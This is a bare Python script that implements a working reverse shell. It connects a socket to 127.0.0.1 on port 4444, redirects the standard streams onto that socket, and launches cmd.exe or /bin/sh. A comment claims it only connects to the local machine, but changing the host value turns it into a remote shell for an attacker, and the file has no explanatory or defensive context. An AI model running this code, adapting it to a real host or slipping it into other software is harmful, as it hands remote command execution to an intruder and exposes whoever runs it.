import socket
import subprocess
import os

HOST = "127.0.0.1"  # Only connects to yourself
PORT = 4444

s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
s.connect((HOST, PORT))
os.dup2(s.fileno(), 0)  # Redirect stdin
os.dup2(s.fileno(), 1)  # Redirect stdout
os.dup2(s.fileno(), 2)  # Redirect stderr
subprocess.call(["cmd.exe" if os.name == "nt" else "/bin/sh"])